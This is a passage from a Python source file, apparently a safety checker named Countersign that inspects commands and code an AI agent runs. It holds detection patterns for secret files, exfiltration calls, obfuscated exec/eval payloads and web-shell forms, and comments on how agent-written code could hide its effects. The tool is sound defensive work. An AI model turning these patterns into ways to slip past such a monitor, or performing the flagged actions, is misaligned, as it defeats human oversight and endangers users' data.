        found = [m for s in scripts for m in _SED_EXEC.finditer(s)]
        if not found:
            return None
        cmds = [m.group(1).strip() for m in found if m.group(1) and m.group(1).strip()]
        return cmds, any(not (m.group(1) or "").strip() for m in found)
    if base in ("awk", "gawk"):
        scripts, _, words = _split_program(args, _AWK_VALUE_OPTS)
        scripts = scripts or words[:1]
        program = "\n".join(scripts)
        total = len(_AWK_EXEC.findall(program))
        if not total:
            return None
        literal = [next(g for g in m.groups() if g is not None) for m in _AWK_LITERAL_EXEC.finditer(program)]
        return literal, total > len(literal)
    return None


def _project_rel(path: str, policy: dict) -> str:
    """The path relative to the folder the command runs in when it is inside it (so the names of the folders above
    the project, like a Temp folder, are never mistaken for part of it); otherwise the path as given."""
    try:
        p = Path(os.path.expanduser(path.strip().strip("\"'")))
        if not p.is_absolute() or not policy.get("_cwd"):
            return path
        return str(p.resolve().relative_to(_cwd(policy).resolve())).replace("\\", "/")
    except (ValueError, OSError):
        return path


def _outside_project(path: str, policy: dict) -> bool:
    """True when this path is outside the project (its git repository, else the folder the command runs in)."""
    if not policy.get("_cwd"):
        return False
    try:
        p = Path(os.path.expanduser(path.strip().strip("\"'")))
        p = (p if p.is_absolute() else _cwd(policy) / p).resolve()
        root = (_gitmod().toplevel(_cwd(policy)) or _cwd(policy)).resolve()
        return p != root and root not in p.parents
    except Exception:
        return False


_SCRIPT_LIMIT = 512_000


def _script_text(path: str, policy: dict):
    """(the path as given, its text) for a script file a command runs, or (path, None) when it can't be read."""
    raw = path.strip().strip("\"'")
    if os.name == "nt":
        m = re.match(r"^/([a-zA-Z])/(.*)$", raw)
        if m:
            raw = f"{m.group(1)}:/{m.group(2)}"
    p = Path(os.path.expanduser(raw))
    p = p if p.is_absolute() else _cwd(policy) / p
    try:
        if p.is_file() and p.stat().st_size <= _SCRIPT_LIMIT:
            text = p.read_text(encoding="utf-8", errors="replace")
            if "\x00" not in text[:4096]:                   # a program, not a script: nothing to read
                return path, text
    except OSError:
        pass
    return path, None


_SKIP_DIRS = {".git", "node_modules", "vendor", ".venv", "venv", "__pycache__", "dist", "build", ".next", "target", ".tox"}


def _search_reaches_secrets(a, base: str, args: list, policy: dict) -> None:
    """A recursive search over folders holding secret files: matching lines (passwords, keys) would reach the AI.
    (rg, ag and ack skip hidden files such as .env unless told otherwise.)"""
    low = [x.lower() for x in args]
    if base in ("grep", "egrep", "fgrep"):
        if not any(re.fullmatch(r"-[a-zA-Z]*[rR][a-zA-Z]*", x) or x in ("--recursive", "--dereference-recursive") for x in args):
            return
    elif base in ("rg", "ag", "ack"):
        if not any(x in ("--hidden", "-.", "--no-ignore", "--unrestricted") or re.fullmatch(r"-u+", x) for x in args):
            return
    elif base == "findstr":
        if "/s" not in low:
            return
    else:
        return
    operands = [x for x in args if not x.startswith("-") and not (base == "findstr" and x.startswith("/"))]
    paths = operands if any(x in ("-e", "--regexp", "-f", "--file") for x in args) else operands[1:]
    excludes = [x.split("=", 1)[1] for x in args if x.startswith(("--exclude=", "--exclude-dir=", "--glob=!", "-g=!"))]
    excludes += [args[i + 1].lstrip("!") for i, x in enumerate(args[:-1]) if x in ("--exclude", "--exclude-dir", "-g", "--glob") and args[i + 1].startswith("!") or x in ("--exclude", "--exclude-dir")]
    cwd = _cwd(policy)
    roots = [r for r in paths if (Path(r) if Path(r).is_absolute() else cwd / r).is_dir()] or (["."] if not paths else [])
    found, seen = [], 0
    for r in roots[:3]:
        root = Path(r) if Path(r).is_absolute() else cwd / r
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d not in _SKIP_DIRS and not any(fnmatch.fnmatch(d, e) for e in excludes)]
            for f in filenames:
                seen += 1
                if is_secret_path(f, policy) and not any(fnmatch.fnmatch(f, e) for e in excludes):
                    found.append(os.path.relpath(os.path.join(dirpath, f), cwd).replace("\\", "/"))
            if seen > 5000 or len(found) >= 5:
                break
    if found:
        a.add("secrets", f"searches files that include {_describe(found)}; matching lines (passwords, keys) would reach the AI",
              "Nothing to undo once read. Leave them out: `--exclude=.env`, or search only the code folders.")


_SCRIPT_KINDS = {".sh": "shell", ".bash": "shell", ".zsh": "shell", ".ksh": "shell", ".ps1": "powershell", ".psm1": "powershell",
                 ".bat": "cmd", ".cmd": "cmd", ".py": "python", ".js": "node", ".mjs": "node", ".cjs": "node", ".ts": "node",
                 ".php": "php", ".rb": "ruby", ".pl": "perl"}


def _script_kind(path: str, text: str) -> str:
    first = text.split("\n", 1)[0]
    parts = first[2:].split() if first.startswith("#!") else []
    if parts:
        prog = _base(parts[0])
        if prog == "env":                                   # #!/usr/bin/env python3, #!/usr/bin/env -S node --flag
            rest = [p for p in parts[1:] if not p.startswith("-")]
            prog = _base(rest[0]) if rest else prog
        prog = re.sub(r"[\d.]+$", "", prog) or prog        # python3.11 -> python
        if prog in SHELLS:
            return "shell"
        if prog in INTERPRETERS or prog + "3" in INTERPRETERS:
            return prog
    return _SCRIPT_KINDS.get(os.path.splitext(path.lower())[1], "shell" if not os.path.splitext(path)[1] else "")


def _own_cli(a, words: list, policy: dict, depth: int) -> None:
    """Countersign's own command line (`countersign.py explain …`), weighed by what was asked of it."""
    sub = next((w for w in words if not w.startswith("-")), "")
    rest = words[words.index(sub) + 1:] if sub in words else []
    if sub == "hook":
        a.add("policy", "feeds Countersign's hook by hand, which writes entries into Countersign's own record")
    elif sub in ("explain", "log", "verify", "glossary", "journal", "radar") or (sub == "policy" and "--init" not in rest) \
            or (sub == "stack" and (not rest or rest[0] in ("show", "next") or "--dry-run" in rest)) or (sub == "report" and "--out" not in rest) \
            or (sub == "undo" and "--yes" not in rest) or not sub:
        a.add("read", f"runs Countersign's own `{sub or 'help'}` command, which only reads")
    else:
        a.add("change", f"runs Countersign's own `{sub}` command, which writes files or moves branches in this repository",
              "`countersign.py undo` puts back the git steps it recorded.")
    for i, w in enumerate(rest):                          # a test command it runs after each merge
        value = rest[i + 1] if w == "--test" and i + 1 < len(rest) else (w.split("=", 1)[1] if w.startswith("--test=") else None)
        if value and depth < 3:
            inner = analyse_command(value, policy, depth + 1)
            for f in inner.findings:
                if f["cat"] not in ("read", "run"):
                    a.add(f["cat"], f"the test command it runs, `{value[:60]}`, {f['why']}", f.get("undo"))


def _run_script(a, path: str, policy: dict, depth: int, kind: str | None = None, operands=()) -> None:
    """Reads the script a command runs and weighs what is inside, as if it had been typed. `operands` are the
    words after the script on its command line (`python3 fix.py data/customers.csv`)."""
    name = os.path.basename(path.strip("\"'").replace("\\", "/"))
    if name == "countersign.py" and _resolve(path.strip("\"'"), policy) == os.path.realpath(str(ROOT / "bin" / "countersign.py")):
        _own_cli(a, list(operands), policy, depth)       # Countersign itself: weigh the command asked for, not its source
        return
    if any(os.path.basename(m.replace("\\", "/")) == name for m in a.downloaded):
        a.add("destructive", f"runs `{path}`, which this same command downloads first: code from the internet that nobody reads before it runs",
              "None. Save the script, read it, then run it.")
        return
    shown, text = _script_text(path, policy)
    if text is None:
        made = [m for m in a.made_files if os.path.basename(m) == os.path.basename(path.strip("\"'"))]
        if made:
            _unreadable(a, f"runs `{path}`, which this same command {'downloads' if made[0] in a.downloaded else 'writes'} first, "
                           "so nobody can read it before it runs", "None. Save it, read it, then run it.")
        return
    kind = kind or _script_kind(path, text) or "shell"
    where = f"`{shown}`"
    if kind in ("shell", "powershell", "cmd"):
        if depth < 3:
            inner = analyse_command(text, policy, depth + 1)
            for f in inner.findings:
                if f["cat"] not in ("read", "run"):
                    a.add(f["cat"], f"{where} {f['why']}", f.get("undo"), **{k: v for k, v in f.items() if k not in ("cat", "why", "undo")})
            if inner.evidence:
                a.proof(inner.evidence)
    else:
        mode, added = _provenance(path, policy, a)
        # A script the agent may have written is weighed like code typed on the command line, not like the
        # project's own tools: everything it does, not only a plain wipe or a write over a file git has no copy of
        _scan_code(a, kind, text, policy, depth, where, operands, script=True)
        if mode:
            _vet_agent_code(a, kind, text, policy, depth, where, operands, mode=mode, added=added, path=path)


# Other languages have no parser in Python's standard library. For code the agent wrote in them, every call that
# touches files, runs programs, talks to the network or runs more code must be handed plain, written-out values
# (which the regular scan then weighs); a value put together in code pauses. (name, how many leading arguments count)
_OTHER = _KNOW.get("other_languages", {})
_OTHER_EFFECTS = {lang: [(pat, int(n)) for pat, n in items] for lang, items in _OTHER.get("effects", {}).items()}
_OTHER_DYNAMIC = dict(_OTHER.get("dynamic", {}))
_OTHER_LANG = dict(_OTHER.get("aliases", {}))


def _literal_args(code: str, start: int, count: int) -> bool:
    """True when the first `count` arguments at `start` (after the name: `(`, or a space for Ruby and Perl calls
    without brackets) are plain written-out strings, numbers, or lists of them. A missing argument counts as plain."""
    i, n = start, len(code)
    while i < n and code[i] in " \t":
        i += 1
    if i < n and code[i] == "(":
        i += 1
    for k in range(count):
        while i < n and code[i] in " \t\r\n":
            i += 1
        if i >= n or code[i] in ");\n":
            return True
        c = code[i]
        if c in "'\"`":
            j, esc = i + 1, False
            while j < n:
                if esc:
                    esc = False
                elif code[j] == "\\":
                    esc = True
                elif code[j] == c:
                    break
                elif c in "`\"" and code[j] in "$#" and j + 1 < n and code[j + 1] in "{(" :
                    return False                           # `${x}`, "#{x}", "$(…)": a value put in while it runs
                elif c == '"' and code[j] == "$" and j + 1 < n and (code[j + 1].isalpha() or code[j + 1] == "_"):
                    return False                           # "$var" in PHP and Perl
                j += 1
            i = j + 1
        elif c == "[":
            depth, j = 1, i + 1
            while j < n and depth:
                depth += {"[": 1, "]": -1}.get(code[j], 0)
                j += 1
            inner = code[i + 1:j - 1]
            if re.search(r"[A-Za-z_$@]", re.sub(r"""(['"])(?:\\.|(?!\1).)*\1""", "", inner)):
                return False
            i = j
        elif c.isdigit():
            while i < n and (code[i].isalnum() or code[i] == "."):
                i += 1
        elif c in "{":                                    # an options object comes after the values that matter
            return True
        else:
            return False
        while i < n and code[i] in " \t":
            i += 1
        if i < n and code[i] in "+.~" and not code[i:i + 3] == "...":
            return False                                   # 'a' + b, 'a' . $b: put together while it runs
        if i < n and code[i] == ",":
            i += 1
            continue
        return True
    return True


def _vet_other(a, lang: str, code: str, where: str) -> None:
    """Code the agent wrote in JavaScript, PHP, Ruby or Perl (see _OTHER_EFFECTS)."""
    family = _OTHER_LANG.get(lang)
    if not family or family not in _OTHER_EFFECTS or len(code) > 200_000:
        return
    masked = re.sub(r"(?m)^\s*(?://|#).*$", "", code)
    dyn = re.search(_OTHER_DYNAMIC[family], masked) if _OTHER_DYNAMIC.get(family) else None
    if dyn:
        _unreadable(a, f"{where} runs code or calls a function that is only chosen while it runs (`{dyn.group(0).strip()[:40]}`), "
                       "so nobody can check it first", "None known. Ask for the plain version, or read the code and approve it.")
        return
    for pattern, count in _OTHER_EFFECTS[family]:
        for m in re.finditer(pattern, masked):
            after = masked[m.end():m.end() + 1]
            if family == "node" and after not in ("(", " ", "\t"):
                continue
            if family in ("node", "php") and after != "(" and not masked[m.end():].lstrip(" \t").startswith("("):
                continue
            if not _literal_args(masked, m.end(), count):
                line = masked.count("\n", 0, m.start()) + 1
                snippet = masked[m.start():m.start() + 60].split("\n")[0].strip()
                _unreadable(a, f"{where}: what `{m.group(0).strip()}` is given is only worked out while it runs "
                               f"(line {line}: `{snippet}`), so nobody can check it first",
                            "None known. Ask for the plain version (the paths and commands written out), or read the code and approve it.")
                return


def _code_on_stdin(base: str, words: list) -> bool:
    """True when the interpreter reads its program from standard input (python3 - <<EOF, node <<EOF), not data for
    a script or for code given with -c."""
    rest, _ = _split_stdin(words)
    low = [x.lower() for x in rest]
    if any(x in ("-c", "-m", "-e", "-r", "--eval", "-p", "--print") or re.fullmatch(r"-[a-zA-Z]*[cem]", x) for x in low):
        return False
    return not [x for x in rest if not x.startswith("-")] or "-" in rest


def _vet_agent_code(a, lang: str, code: str, policy: dict, depth: int, where: str, operands=(), mode: str = "strict",
                    added=None, path: str = "") -> None:
    """Code the agent wrote (see _vet_code): Python is worked through in full; other languages must hand plain,
    written-out values to anything that touches files, programs or the network."""
    try:
        if lang in ("python", "python3", "py"):
            if path:
                code = _script_source(path, policy) or code
            _vet_code(a, code, policy, depth, where, operands, mode, added, script=path)
        elif mode == "strict":
            _vet_other(a, lang, code, where)
    except Exception as err:                              # never let the check itself stop the reading
        log_error("vet", err)


# Code handed to an interpreter (python -c, node -e, a .py file, a here-document fed to python…)
_CODE_DELETE = re.compile(r"rmtree|\bos\.(?:remove|unlink|rmdir|removedirs)\b|\.unlink\(|send2trash|\.(?:rm|rmdir|unlink)(?:Sync)?\s*\(|"
                          r"\brimraf\b|FileUtils\.(?:rm|remove)\w*|\bFile\.delete|\bDir\.(?:delete|rmdir|unlink)|\bunlink\b|\brmdir\s*\(|"
                          r"remove_dir_all|remove_file|Remove-Item|\brm\s+-[a-zA-Z]*[rf]|\bdrop\s+(?:table|database|schema)\b|"
                          r"\btruncate\s+table\b|\.drop\(\s*\)|deleteMany\(\s*\{\s*\}\s*\)|\bshutil\.move\b", re.I)
_CODE_SHELL = re.compile(r"\bos\.system\b|\bsubprocess\b|\bos\.popen\b|child_process|\bexecSync\b|\bspawnSync\b|\bshell_exec\b|"
                         r"\bpassthru\b|\bsystem\s*\(|\bproc_open\b|\bpopen\b|Runtime\.getRuntime|%x\{|IO\.popen|Open3|`[^`\n]+`")
_CODE_NET = re.compile(r"requests\.(?:get|post|put|patch|delete|request)|urlopen|urllib|http\.client|httpx|aiohttp|\bfetch\s*\(|axios|"
                       r"XMLHttpRequest|curl_exec|curl_init|Net::HTTP|LWP::|HTTP::Tiny|\bsocket\b|https?\.request|WebClient|"
                       r"Invoke-WebRequest|file_get_contents\(\s*['\"]https?:|smtplib|ftplib|paramiko", re.I)
_CODE_SEND = re.compile(r"requests\.(?:post|put|patch)|method\s*[:=]\s*['\"](?:POST|PUT|PATCH)|\.post\(|\.put\(|urlopen\([^)]*,|"
                        r"sendall|\.send\(|smtplib|ftplib|storbinary|paramiko|curl_setopt", re.I)
_CODE_ENV_DUMP = re.compile(r"(?:print|console\.log|echo|var_dump|print_r|puts|p|json\.dumps|JSON\.stringify)\s*\(?\s*(?:dict\(\s*)?"
                            r"(?:os\.environ|process\.env|\$_ENV|\$_SERVER|ENV)\s*\)?\s*\)?(?!\s*[\[.(])")
_CODE_WRITE = re.compile(r"open\([^)]*['\"][wa]b?\+?['\"]|\bopen\s*\(?[^)\n]*['\"]\+?>|write_text|write_bytes|writeFile(?:Sync)?|appendFile|"
                         r"createWriteStream|file_put_contents|File\.write|fopen\([^)]*['\"][wax]|\bf?truncate(?:Sync)?\s*\(|\.truncate\s*\(", re.I)
# Code that moves, renames or copies files over others
_CODE_MOVE = re.compile(r"\bos\.(?:rename|renames|replace)\b|\.rename\s*\(|\bfs\.(?:promises\.)?(?:rename|copyFile|cp)(?:Sync)?\b|"
                        r"\bshutil\.(?:copy\w*|move)\b|\bcopyfile\b|\bFile\.(?:Move|Copy|Replace|rename)\b|\bFileUtils\.(?:mv|move|cp|copy)\b|"
                        r"\brename\s*\(\s*['\"$]|\bcopy\s*\(\s*['\"$]")
# Every string written in code, triple-quoted and template strings included (SQL is often kept in those)
_CODE_STRINGS = re.compile(r'"""(.*?)"""|\'\'\'(.*?)\'\'\'|"((?:\\.|[^"\\\n])*)"|\'((?:\\.|[^\'\\\n])*)\'|`((?:\\.|[^`\\])*)`', re.S)
# SQL in such a string (sqlite3, a database driver): the statement runs to its `;` or the end of the string
_CODE_SQL = re.compile(r"(?is)\b(?:delete\s+from|update\s+[`\"\[]?[\w$.]+[`\"\]]?\s+set|drop\s+(?:table|database|schema)|truncate\b|"
                       r"alter\s+table)\b[^;]*")
# A database file opened from code, and SQL handed over in a form nobody can read before it runs
_CODE_DB_OPEN = re.compile(r"sqlite3?\.connect\s*\(|\bnew\s+(?:sqlite3\.)?Database\s*\(|better-sqlite3|\bSQLite3(?:::new|\s*\()|"
                           r"\bsqlite_open\b|['\"]sqlite:", re.I)
_CODE_SQL_BUILT = re.compile(r"\b(?:execute|executescript|executemany|exec|run|query|prepare)\s*\(\s*"
                             r"(?:(?![rfbu]?['\"`]|\))\S|[rfbu]?['\"`][^'\"`]*['\"`]\s*(?:\+|%|\.format|\.join|\|\|))", re.I)


def _code_strings(code: str, cap: int = 400) -> list:
    out = []
    for m in _CODE_STRINGS.finditer(code):
        out.append(next((g for g in m.groups() if g is not None), ""))
        if len(out) >= cap:
            break
    return out
_CODE_STRING = re.compile(r"""'([^'\n]{1,300})'|"([^"\n]{1,300})\"""")
_LIT = r"""(?:'[^'\n\\]{0,200}'|"[^"\n\\]{0,200}")"""
# Strings written in pieces: '/redteam/cs' + '-home', 'o' 's' (Python joins strings written side by side)
_LIT_PAIR = re.compile(rf"""(['"])([^'"\n\\]{{0,300}})\1[ \t]*(?:\+|\.)?[ \t]*(['"])([^'"\n\\]{{0,300}})\3""")
# A command given as a list of words: subprocess.run(['git', 'push', '--force']), system('git', 'push'), spawn('git', ['push'])
_ARGV_LIST = re.compile(rf"[\[(]\s*({_LIT}(?:\s*,\s*{_LIT})+)\s*,?\s*[\])]")
_ARGV_SPLIT = re.compile(rf"({_LIT})\s*,\s*\[\s*({_LIT}(?:\s*,\s*{_LIT})*)\s*,?\s*\]")


def _join_literals(code: str) -> str:
    """Code with strings written in pieces joined into one: '/redteam/cs' + '-home' becomes '/redteam/cs-home'."""
    if len(code) > 500_000:
        return code
    for _ in range(6):
        joined = _LIT_PAIR.sub(lambda m: m.group(1) + m.group(2) + m.group(4) + m.group(1), code)
        if joined == code:
            break
        code = joined
    return code


def _argv_lists(code: str) -> list:
    """Commands given to a program as lists of words, joined into command lines, when the first word is a program."""
    out = []
    for m in list(_ARGV_SPLIT.finditer(code)) + list(_ARGV_LIST.finditer(code)):
        parts = re.findall(_LIT, m.group(0) if m.re is _ARGV_SPLIT else m.group(1))
        words = [p[1:-1] for p in parts]
        if words and _base(words[0]) in _known_programs() and len(words) > 1:
            line = _join(words)
            if line not in out:
                out.append(line)
        if len(out) >= 5:
            break
    return out
# Code that decodes or downloads more code and runs it: exec(base64.b64decode(…)), eval(atob(…)), new Function(…)
_CODE_HIDDEN = re.compile(r"\b(?:exec|eval)\s*\(\s*(?:[\w.]*(?:b64decode|b32decode|a85decode|decompress|unhexlify|fromhex|rot13|decode|atob|"
                          r"Buffer\.from|codecs|requests|urlopen|fetch|gzinflate|base64_decode|str_rot13|unpack|compile)|"
                          r"\$_(?:GET|POST|REQUEST|COOKIE))|\bnew\s+Function\s*\(|\bFunction\s*\(\s*atob|"
                          r"\b(?:assert|create_function|preg_replace)\s*\([^)]*(?:base64_decode|gzinflate|\$_(?:GET|POST))", re.I)
_SECRETISH = re.compile(r"(?:^|[/\\])(?:\.env(?:\.[\w.-]+)?|id_(?:rsa|dsa|ecdsa|ed25519)|\.aws[/\\]credentials|\.git-credentials|"
                        r"\.netrc|\.npmrc|\.pypirc|credentials\.json)$")


def _existing_files(names, policy: dict, cap: int = 60) -> list:
    """The names (paths written in code, a program's arguments) that are files right now, in order, without repeats."""
    out, seen = [], set()
    base_dir = _cwd(policy) if policy.get("_cwd") else None
    folders = [base_dir] + [Path(x) for x in policy.get("_alt_cwds") or ()]
    for n in list(names)[:cap]:
        n = (n or "").strip()
        if not n or n in seen or len(n) > 260 or "\n" in n or base_dir is None:
            continue
        seen.add(n)
        try:
            p = Path(os.path.expanduser(n))
            if any((p if p.is_absolute() else d / p).is_file() for d in folders):
                out.append(n)
        except (OSError, ValueError):
            pass
    return out


_W_MODE = r"""(?:mode\s*=\s*)?[rbfu]?['"](?:[wax]|r[bt]?\+)"""
_ARG = r"(?P<a>[^,()\n]{1,280}?)"
# Calls that write over, empty or move away a file, with the argument that names it
_CODE_TARGET_CALLS = [
    re.compile(rf"\bopen\s*\(\s*{_ARG}\s*,\s*{_W_MODE}"),                                       # Python, Ruby open(f, 'w')
    re.compile(rf"\bfopen\s*\(\s*{_ARG}\s*,\s*['\"](?:[wax]|r\+)"),                             # PHP, C
    re.compile(rf"\bFile\.open\s*\(\s*{_ARG}\s*,\s*['\"](?:[wax]|r\+)"),                        # Ruby
    re.compile(rf"\bPath\s*\(\s*{_ARG}\s*\)\s*\.(?:write_text|write_bytes|unlink|rename|replace|touch|open\s*\(\s*{_W_MODE})"),
    re.compile(rf"(?:writeFile|appendFile|createWriteStream|truncate|ftruncate|file_put_contents|File\.write|IO\.write)(?:Sync)?\s*\(\s*{_ARG}\s*[,)]"),
    re.compile(r"(?:\bos\.(?:rename|renames|replace)|\bshutil\.move|\bfs\.(?:promises\.)?rename(?:Sync)?|\bFileUtils\.(?:mv|move)|"
               r"\bFile\.(?:Move|Replace|rename)|(?<![\w.])rename)\s*\(\s*(?P<a>[^)\n]{1,300})"),            # moves: both names
    re.compile(r"\bopen\s*\(?\s*(?:my\s+)?[$\w]+\s*,\s*['\"]\+?>>?\s*(?P<a>[^'\"\n]+)['\"]"),           # Perl open(F, ">file")
    re.compile(r"\bopen\s*\(?\s*(?:my\s+)?[$\w]+\s*,\s*['\"]\+?>>?['\"]\s*,\s*(?P<a>[^,()\n]{1,280})"),  # Perl open(my $f, '>', $p)
]
# Copies: only the last name (the one written over) matters
_CODE_COPY_CALL = re.compile(r"(?:\bshutil\.copy\w*|\bcopyfile|\bfs\.(?:promises\.)?(?:copyFile|cp)(?:Sync)?|\bFileUtils\.(?:cp|copy)|"
                             r"\bFile\.Copy|(?<![\w.])copy)\s*\(\s*(?P<a>[^)\n]{1,300})")


def _write_targets(code: str):
    """The file names code writes over, empties or moves away, when they are written out in the call
    (`open('data.csv', 'w')`, `fs.writeFileSync("x", …)`) or kept in a variable first (`p = 'data.csv'; open(p, 'w')`).
    Returns (names, True when one of those files is the program's own command-line argument: open(sys.argv[1], 'w'))."""
    names = {m.group(1): m.group(3) for m in re.finditer(r"(?<![\w.])([A-Za-z_$][\w$]*)\s*=\s*[rbfu]?(['\"])([^'\"\n]{1,260})\2", code)}
    out, argv = [], False

    def take(arg: str, last_only: bool = False):
        nonlocal argv
        if re.search(r"\b(?:ARGV|argv)\b", arg):
            argv = True
        found = []
        for lit in re.finditer(r"[rbfu]?(['\"])([^'\"\n]{1,260})\1|(?<![\w.'\"])([A-Za-z_$][\w$]*)(?![\w(])", arg):
            if lit.group(2):
                found.append(lit.group(2))
            elif lit.group(3) in names:
                found.append(names[lit.group(3)])
        out.extend(found[-1:] if last_only else found)

    for pattern in _CODE_TARGET_CALLS:
        for m in pattern.finditer(code):
            take(m.group("a"))
    for m in _CODE_COPY_CALL.finditer(code):
        take(m.group("a"), last_only=True)
    return out, argv


def _scan_code(a, lang: str, code: str, policy: dict, depth: int, where: str, operands=(), script: bool = False) -> None:
    """What a piece of program code does that matters here: deleting, running shell commands, reading secret
    files, sending data out, printing every environment variable, writing files. `operands` are the words the
    code is handed on its command line (`python3 -c CODE data.csv`): it may well open those. `script` is set for a
    file of code (an app, a tool) rather than a snippet written for this one command: there only a plain wipe of a
    table, or a write aimed at a named file git has no copy of, counts."""
    before = len(a.findings)
    code = _join_literals(code)
    if re.match(r"\s*(?:\$\(|`)", code):
        fetched =re.search(r"\b(curl|wget|iwr|irm|invoke-webrequest|invoke-restmethod)\b", code, re.I)
        _unreadable(a, f"runs {lang} code that is {'downloaded' if fetched else 'produced'} at run time, so nobody can read it first",
                    "None. Save the code to a file and read it before running it.")
        return
    hidden = _CODE_HIDDEN.search(code)
    if hidden:
        _unreadable(a, f"{where} decodes code and runs it (`{hidden.group(0)[:40]}`), so nobody can read what it does first",
                    "None. Decode it and read it before running it.")
    literals = [x or y for x, y in _CODE_STRING.findall(code)]
    secrets = sorted({s for s in literals if is_secret_path(s.strip(), policy) or _SECRETISH.search(s.strip())})
    m = _CODE_DELETE.search(code)
    if m:
        a.add("destructive", f"{where} deletes files or data (`{m.group(0).strip().rstrip('(').strip()}`)", "Depends on what it deleted; check git and backups.")
    # SQL in the code's strings is weighed like SQL typed into a database client: DELETE FROM orders (no WHERE)
    # empties the table, DELETE … WHERE id = 7 changes one row
    strings = _code_strings(code)
    sql_seen = False
    for s in strings:
        for sm in list(_CODE_SQL.finditer(s))[:5]:
            sql_seen = True
            kind, why = _sql_kind(sm.group(0))
            if kind == "destructive" and (not script or why.startswith(("deletes every row in a table", "drops or empties",
                                                                         "changes every row in a table"))):
                a.add("destructive", f"{where} runs SQL that {why}", _BACKUP_UNDO)
                break
        else:
            continue
        break
    # Writing, moving or copying files, or opening a database, while naming a file git has no copy of (in the code
    # or on its command line)
    writes, opens_db = bool(_CODE_WRITE.search(code) or _CODE_MOVE.search(code)), bool(_CODE_DB_OPEN.search(code))
    if script:
        if writes:
            targets, argv = _write_targets(code)
            lost = _lost_files(_existing_files(targets + (list(operands) if argv else []), policy), policy)
            if lost:
                a.add("destructive", f"{where} writes over or moves away `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}",
                      "None: if it was replaced or moved away, git can't bring it back.")
    elif writes or opens_db:
        lost = _lost_files(_existing_files([s for s in strings if len(s) < 260] + list(operands), policy), policy)
        if lost and writes:
            a.add("destructive", f"{where} writes, moves or copies files and names `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}",
                  "None: if it was replaced or moved away, git can't bring it back.")
        elif lost and _CODE_SQL_BUILT.search(code):
            a.add("destructive", f"{where} opens `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}, and runs SQL that is put together while it "
                  "runs, so nobody can read what it changes first", _BACKUP_UNDO)
        elif lost and not sql_seen and re.search(r"(?i)\b(?:delete|update|drop|truncate|alter|insert|replace|vacuum|attach)\b",
                                                 " ".join(strings)):
            a.add("destructive", f"{where} opens `{lost[0][0]}`, {_LOSS_WHY[lost[0][1]]}, and sends SQL Countersign can't read in full",
                  _BACKUP_UNDO)
    if _CODE_SHELL.search(code):
        commands = [s for s in literals if " " in s.strip() and _base(s.split()[0]) in _known_programs()][:5]
        commands += [c for c in _argv_lists(code) if c not in commands][:5]
        for s in commands:
            if depth < 3:
                inner = analyse_command(s, policy, depth + 1)
                for f in inner.findings:
                    if f["cat"] not in ("read", "run"):
                        a.add(f["cat"], f"{where} runs `{s[:60]}`: {f['why']}", f.get("undo"))
    sends = bool(_CODE_NET.search(code) and _CODE_SEND.search(code))
    if secrets and sends:
        a.add("exfiltration", f"{where} reads {_describe(secrets)} and sends data over the network",
              "Can't be recalled once sent. If it held passwords or keys, change them.")
    elif secrets:
        a.add("secrets", f"{where} reads {_describe(secrets)}, which holds passwords or keys; its contents would reach the AI",
              "Nothing to undo once read. Keep secrets out of the AI's view.")
    elif sends:
        a.add("publish", f"{where} sends data over the internet", "Undo through that service, if it allows it.")
    if _CODE_ENV_DUMP.search(code):
        a.add("secrets", f"{where} prints every environment variable; these often hold keys and passwords",
              "Nothing to undo, but anything printed is now in the AI's context.")
    if len(a.findings) == before and _CODE_WRITE.search(code):
        a.add("change", f"{where} writes files", "`git restore` the files it wrote.")


# ─── Code the agent wrote for itself: every effect must be known before it runs ───
# Python code the agent wrote (python -c, code on standard input, a script outside the project or not in git yet)
# is parsed and each effect worked out from the code itself (bin/countersign_code.py): chr() codes, base64, joins and
# helper functions fold back to their real values and are weighed like typed commands; an effect only known while
# the code runs pauses. A script git already has (unchanged) is the project's own code and keeps the lighter scan.

def _codemod():
    import countersign_code as cc             # lives next to this file
    return cc


def _provenance(path: str, policy: dict, a=None) -> tuple:
    """(mode, added lines) for a script a command runs: 'strict' when the agent may have written it (outside the
    project, not in git, ignored, written by this same command), 'changed' with the line numbers changed since the
    last commit for a tracked script with edits, '' for a tracked, unchanged script."""
    raw = path.strip().strip("\"'")
    if a is not None and any(os.path.basename(m) == os.path.basename(raw) for m in a.made_files):
        return "strict", None
    if not policy.get("_cwd") or _outside_project(raw, policy):
        return "strict", None
    try:
        p = Path(os.path.expanduser(raw))
        p = p if p.is_absolute() else _cwd(policy) / p
        cg = _gitmod()
        folder = p.parent
        if cg.run(folder, ["ls-files", "--error-unmatch", "--", p.name], timeout=5)[0] != 0:
            return "strict", None
        if _agent_committed(cg, folder, p.name):
            return "strict", None
        code, out, _ = cg.run(folder, ["diff", "--no-ext-diff", "--no-color", "-U0", "HEAD", "--", p.name], timeout=10)
        if code != 0 or not out.strip():
            return "", None
        added = set()
        for m in re.finditer(r"^@@ -\S+ \+(\d+)(?:,(\d+))? @@", out, re.M):
            start, count = int(m.group(1)), int(m.group(2) if m.group(2) is not None else 1)
            added.update(range(start, start + count))
        return "changed", added
    except Exception:
        return "strict", None


def _agent_committed(cg, folder, name: str) -> bool:
    """Whether the last commit that changed this file came in through a git step the agent took (the ledger notes how
    each step moved the branches): a script the agent wrote and committed itself is still a script nobody has read."""
    try:
        entries = read_ledger(project_dir(), last=2000)
    except Exception:
        return False
    moves = []
    for e in entries:
        g = e.get("git") if isinstance(e, dict) else None
        refs = ((g.get("changes") or {}).get("refs") or {}) if isinstance(g, dict) else {}
        for ref, pair in refs.items() if isinstance(refs, dict) else ():
            if str(ref).startswith("refs/heads/") and isinstance(pair, list) and len(pair) == 2 and pair[1]:
                moves.append((pair[0], pair[1]))
    if not moves:
        return False
    code, last, _ = cg.run(folder, ["log", "-1", "--format=%H", "--", name], timeout=5)
    last = (last or "").strip()
    if code != 0 or not last:
        return False
    for old, new in reversed(moves[-40:]):
        if cg.run(folder, ["merge-base", "--is-ancestor", last, new], timeout=5)[0] == 0 and \
                not (old and cg.run(folder, ["merge-base", "--is-ancestor", last, old], timeout=5)[0] == 0):
            return True
    return False


def _script_source(path: str, policy: dict):
    """The text of a Python file as Python itself reads it: in the encoding its first lines declare (PEP 263), so code
    hidden in a UTF-7 file is read the way it will run."""
    try:
        import io
        import tokenize
        raw = path.strip().strip("\"'")
        p = Path(os.path.expanduser(raw))
